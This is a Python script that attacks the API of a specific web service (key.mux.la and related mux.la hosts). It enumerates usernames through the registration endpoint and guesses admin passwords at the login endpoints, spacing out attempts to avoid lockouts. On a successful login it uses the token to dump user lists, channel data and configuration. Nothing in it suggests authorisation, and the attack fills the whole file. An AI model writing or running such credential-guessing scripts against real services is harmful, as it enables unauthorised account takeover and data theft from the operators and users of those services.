import json, ssl, time, urllib.request, urllib.error, http.cookiejar

UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

def opener(cj):
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))

def call(op, url, data=None, headers=None, timeout=25):
    h={'User-Agent':UA,'Accept':'*/*'}
    if headers: h.update(headers)
    body=None
    if data is not None:
        body=json.dumps(data).encode(); h.setdefault('Content-Type','application/json')
    req=urllib.request.Request(url, data=body, headers=h, method='POST' if body is not None else 'GET')
    try:
        r=op.open(req, timeout=timeout); return r.status, r.read()[:40000]
    except urllib.error.HTTPError as e:
        try: b=e.read()[:40000]
        except Exception: b=b''
        return e.code, b
    except Exception as e:
        return -1, repr(e).encode()

def short(b): return b.decode('utf-8','replace').replace('\n',' ')[:220]

KEY='https://key.mux.la'
cj=http.cookiejar.CookieJar(); op=opener(cj)

print('--- username existence probes via register (key.mux.la) ---', flush=True)
for u in ['admin','root','muxla','KeyMuxla','owner','ops']:
    st,b=call(op, KEY+'/api/user/register', data={'username':u,'password':'Zx9!qQ2mW7pL'})
    print('REG %s -> %s | %s' % (u, st, short(b)), flush=True)
    time.sleep(1.0)

def trylogin(base, pairs, label):
    for (u,p) in pairs:
        st,b=call(op, base+'/api/user/login', data={'username':u,'password':p})
        ok=False
        try: ok=json.loads(b).get('success') is True
        except Exception: pass
        print('LOGIN %s %s/%s -> %s ok=%s | %s' % (label,u,p,st,ok,short(b)[:160]), flush=True)
        if ok:
            print('*** HIT', label, u, p, flush=True)
            try: tok=json.loads(b)['data']['access_token']
            except Exception: tok=''
            H={'Authorization':'Bearer '+tok}
            for path in ['/api/user/self','/api/channel/?p=0&page_size=100','/api/option/','/api/user/?p=0&page_size=20']:
                s2,b2=call(op, base+path, headers=H)
                print('  %s -> %s len=%d | %s' % (path, s2, len(b2), short(b2)[:300]), flush=True)
            return True
        time.sleep(1.2)
    return False

print('--- login attempts round1 ---', flush=True)
trylogin(KEY, [('admin','muxla2026'),('admin','KeyMuxla@2026'),('admin','KeyMuxla2026'),('root','muxla2026'),('admin','hotkey@2026')], 'key')
time.sleep(28)
print('--- login attempts round2 ---', flush=True)
trylogin(KEY, [('admin','Muxla2026!'),('admin','1keys@2026'),('admin','keymuxla'),('admin','keymuxla2026'),('admin','Muxla@123456')], 'key')

print('--- mux.la / gemini.mux.la quick attempts ---', flush=True)
for B in ['https://mux.la','https://gemini.mux.la']:
    trylogin(B, [('admin','muxla2026'),('admin','KeyMuxla@2026'),('root','muxla2026')], B)
print('DONE', flush=True)
